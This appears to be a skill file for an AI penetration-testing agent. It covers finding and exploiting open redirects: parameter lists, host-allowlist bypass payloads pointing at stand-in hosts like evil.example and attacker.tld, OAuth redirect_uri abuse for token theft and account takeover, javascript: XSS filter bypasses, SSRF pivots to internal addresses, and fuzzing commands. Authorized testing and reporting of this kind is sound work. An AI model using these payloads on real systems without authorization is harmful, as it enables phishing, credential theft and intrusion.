---
name: open_redirect
description: Open redirect — an app sends a 3xx (or client-side navigation / meta-refresh) to an attacker-controlled destination taken from user input (query param, path, Referer, cookie, fragment). Covers parameter/sink discovery, host-validation bypasses (alt IP notations, network-path //, userinfo @, backslash & parser-differential tricks, whitelist footguns), the OAuth/SSO redirect_uri allowlist class (→ code/token leak → ATO), open-redirect→XSS (javascript:) and →SSRF pivots, DOM-based and fragment-smuggling chains, and SVG-upload redirects. Organized from HackTricks + write-ups.
---

# Open Redirect

The app builds a redirect (`Location:` header, a client-side `location=`/`location.assign`/`location.replace`,
a `<meta http-equiv="refresh">`, or a framework redirect helper) from **user-controlled input** — a
query param, path segment, `Referer`, cookie, or URL fragment — without restricting the destination to
its own origin. On its own it's a **phishing / trust-abuse** primitive, but its real value is as a
**pivot**: it leaks OAuth/SSO codes and tokens (→ account takeover), bypasses SSRF host filters, and
turns into XSS via `javascript:`/`data:` destinations. Treat every redirect param as a lead worth
chaining, not a standalone low.

## 1. Attack surface — where redirects come from

- **Redirect / return-URL params** — the classic sinks. Full param-name list in `wordlists/params.txt`;
  the usual suspects: `next url target rurl dest destination redir redirect_uri redirect_url redirect
  returnTo return_to continue checkout_url goto go to image_url callback_url origin backurl`.
- **Path-embedded redirects** — `/redirect/<dest>`, `/out/<dest>`, `/cgi-bin/redirect.cgi?<dest>`,
  `/login?to=<dest>`, `/click?u=<dest>`.
- **OAuth / SSO / SAML** — `redirect_uri`, `returnTo`, `RelayState`, `state`-adjacent callbacks. The
  highest-value class (§4).
- **Header/cookie-derived redirects** — `Location` built from `Referer` or a `returnUrl` cookie.
- **Client-side / DOM sinks (SPAs)** — code that reads `location.search`/`location.hash`/`postMessage`
  and feeds it to `location.href`/`assign`/`replace`/`window.open`/`history.pushState`. Easy to miss —
  they never touch the server, so no `Location` header appears. Grep built assets:
  ```bash
  rg -n "location\.(assign|replace|href)|window\.open|history\.(pushState|replaceState)|redirect(To)?|returnUrl|return_to|continue|next=" dist/ build/ static/ src/
  ```
  Also look for `hashchange`, `postMessage` handlers, and framework redirect helpers reading query/hash.
- **No-`Location` redirects** — `<meta http-equiv="refresh" content="0;url=//evil.example">` and
  `<script>location = new URLSearchParams(location.search).get('next')</script>` are still exploitable
  for phishing and can chain.
- **SVG upload** — an uploaded SVG served inline runs `onload="window.location='//evil'"` (redirect from
  a file-upload surface — see `payloads/svg_redirect.svg`).

## 2. Detection

Single-URL check — does the param reach `Location`?
```bash
curl -s -I "https://target.tld/redirect?url=//evil.example" | grep -i "^Location:"
```
`scripts/check.sh` wraps this over a candidate list (and tags full-URL vs scheme-relative vs off-by-one
reflections). At scale: mine params/paths with the fuzzing stack (`../reconnaissance/` /
`../../methodology/agent_tooling.md`) and archive.org (`wayback`) for historical redirect endpoints,
then replay each with a marker destination. For SPA/DOM sinks, the grep above + tracing the sink back to
its source is the detection — there's no server signal.

**A reflected marker is not yet a bug** — confirm the browser *actually navigates off-origin* (or the
server emits an off-origin `Location`). A destination that stays same-origin, or is neutralized to a
relative path, is a false positive (§6).

## 3. Host-validation bypasses (when it "only allows our domain")

Validators that check a prefix/substring, parse-then-redirect-raw, or trust naive URL parsing fall to:

- **Alternate host notations to reach loopback/internal** (for the SSRF pivot too, §5) — decimal
  `2130706433`, hex `0x7f000001`, octal `017700000001`, `127.1`, `[::1]`, `[::ffff:127.0.0.1]`, trailing
  dot `127.0.0.1.`, ideographic dots `127。0。0。1`, and **wildcard-DNS-to-loopback** hosts
  (`127.0.0.1.sslip.io`, `lvh.me`, `localtest.me`, `nip.io`) — useful when only "subdomains of X" pass
  but resolution still lands on 127.0.0.1. Full set in `payloads/localhost_notations.txt`.
- **Network-path reference** — `//attacker.tld` is scheme-relative: the browser keeps the current scheme
  and navigates off-site. Beats validators that only prepend a scheme or check a prefix. Variants:
  `///attacker.tld`, `////attacker.tld`, `/\/attacker.tld`, `\/\/attacker.tld`.
- **Userinfo `@` trick** — `https://trusted.tld@attacker.tld/` navigates to **attacker.tld**, but a
  `contains("trusted.tld")` / `startsWith` check "sees" the trusted host in the userinfo.
- **Backslash / parser-differential** — `https://trusted.tld\@attacker.tld` and
  `https://trusted.tld%5C@attacker.tld`: some backends treat `\` as a path char and pass the host
  check, while the browser normalizes `\`→`/` and reads `trusted.tld` as userinfo → lands on
  attacker.tld. Node/PHP/Go URL-parser mismatches keep producing these in 2024+; especially when the app
  validates a *parsed host object* but redirects with the *original raw string*.
- **Whitelist footguns** (from `payloads/host_bypass.txt`): `https://allow@evil.com`,
  `https://evil.com#allow`, `https://evil.com?allow`, `https://evil.com\allow`, `https://evil.com&allow`,
  `http:///////evil.com`, `http:\\\\evil.com`, and **allowlisted-open-redirect chaining** like
  `https://google.com/amp/s/poc.attacker.com`.

## 4. OAuth / SSO allowlist footguns (→ account takeover)

Treat every `redirect_uri`/`returnTo`/`RelayState` allowlist as a high-value target even when it looks
strict — a redirect here leaks the **authorization code / token** → ATO:

- **Regex/glob instead of exact match** — a stored `https://app.example.com/callback` fed to a regex with
  unescaped `.` accepts `https://appXexample.com/callback` (sibling attacker domain).
- **Wildcard host, any path** — `https://app.example.com/*` is exploitable if *any* allowed path contains
  an open redirect, a user-controlled upload, or a script-execution sink.
- **Validate parsed, redirect raw** — validation on a normalized/decoded URL but redirect with the
  original string → encoded delimiters and parser mismatches bring the attacker origin back.
- Always **repeat with the victim already authenticated to the IdP** — silent approval turns a
  "needs login" issue into a one-click code/token leak. Don't assume a redirect behind a CSRF/state
  token is harmless; if the app validates the token and then follows an attacker-controlled redirect,
  the redirect can carry the sensitive state out. Chain into `../auth-oauth`/`../auth-jwt` for the ATO.

## 5. Pivots

**→ XSS.** If the redirect sink accepts a `javascript:` (or `data:`) URL, the script runs on navigation:
`javascript:alert(document.domain)`. Filter bypasses (full corpus in `payloads/js_xss.txt`): CRLF splits
(`java%0d%0ascript%0d%0a:alert(0)`), the `javascript://%250Aalert(1)` comment trick that beats PHP
`FILTER_VALIDATE_URL`, tab/newline injection (`%09`, `%0a`), whitelist-in-comment
(`javascript://whitelisted.com/%0aalert(1)`), and HTML/URL-entity-encoded `javascript:`.

**→ SSRF.** When a server-side fetcher won't hit an internal host directly but *will* follow a redirect,
point it at an app open-redirect that 302s to the internal target (PortSwigger's classic: `stockApi` →
`/product/nextProduct?path=http://192.168.0.12:8080/admin`). Combine with the loopback notations in
`payloads/localhost_notations.txt`. Route the confirmed reach to `../ssrf/`.

**→ Fragment smuggling + client-side traversal (Grafana-style).** Two-part chain:
- *Server-side gap*: a validator that inspects only `URL.Path` and ignores `URL.Fragment` (Go
  `url.Parse` + raw redirect) approves `redirectTo=/%23/..//\//attacker.com` — path is `/`, but the
  emitted `Location` reconstructs from the unsanitized string and leaks the fragment host.
- *Client-side gap*: an SPA helper that fully decodes a path, strips the query to validate, but returns
  the **original** string lets encoded `../` survive
  (`/dashboard/script/%253f%2f..%2f..%2f..%2f..%2f..%2fuser/auth-tokens/rotate`) — the browser later
  walks the traversal to a same-origin gadget. Chained end-to-end this reaches a script loader → fetches
  attacker JS → XSS/ATO. PoC pattern in `payloads/js_xss.txt`.

## 6. False positives & impact

- **Not a bug**: destination neutralized to same-origin / relative; a reflected marker that the browser
  never navigates to; a redirect only reachable via the app's own POST with no cross-site trigger (a
  POST-only open redirect has very limited impact — can't be used for drive-by phishing).
- **Proof required**: the actual off-origin navigation (browser lands on your host) or the off-origin
  `Location` header — plus, for a chain, the escalated effect (leaked `code`/token, internal response,
  executed JS).
- **Impact ladder**: phishing/trust abuse (low, unless POST-only) → **SSRF filter bypass** → **OAuth
  code/token leak → account takeover** → **XSS** (via `javascript:`) → **client-side traversal → ATO**
  (fragment-smuggling chain). Score by what it chains into, not the redirect alone.

## Tools

- **Oralyzer** (`0xNanda/Oralyzer`) — single-target checks, archive.org mining, CRLF-assisted
  `Location` triage: `python3 oralyzer.py -u "https://t/logout?next="` / `--wayback` / `-l cand.txt -crlf`.
- **OpenRedireX** — fuzzer: `cat urls.txt | openredirex -p payloads.txt -k FUZZ -c 50`.
- Heavy param-mining / list-based fuzzing runs on the **VPS** (see `../../methodology/agent_tooling.md`).

## Reporting Notes

State the exact sink (param/path/header/cookie/DOM), the working payload (and *why* the validator was
bypassed — userinfo, parser differential, network-path, etc.), and the **proof of off-origin navigation**.
Lead with the chain where one exists (redirect_uri → code leak → ATO scores far higher than a bare
redirect). Note POST-only limitation when it applies. CWE-601 (Open Redirect); when chained, cite the
downstream class too.

---

Supporting files:
- `wordlists/params.txt` — redirect/return-URL parameter names + redirect path prefixes
- `payloads/host_bypass.txt` — whitelist/host-validation bypasses (userinfo, backslash, network-path, entity)
- `payloads/localhost_notations.txt` — loopback/internal host notations (decimal/hex/octal/IPv6/DNS) for the SSRF pivot
- `payloads/js_xss.txt` — `javascript:`/`data:` redirect→XSS filter-bypass corpus + fragment-smuggling PoC pattern
- `payloads/svg_redirect.svg` — SVG-upload open-redirect template
- `scripts/check.sh` — curl `Location`-header check over a candidate/param list

`open-redirect-agent` reads this file first, then checks these directories and uses them via `Bash`.
Confirm off-origin navigation in a real browser (`agent-browser`/playwright) for DOM/fragment chains.
Heavy fuzzing runs on the VPS.
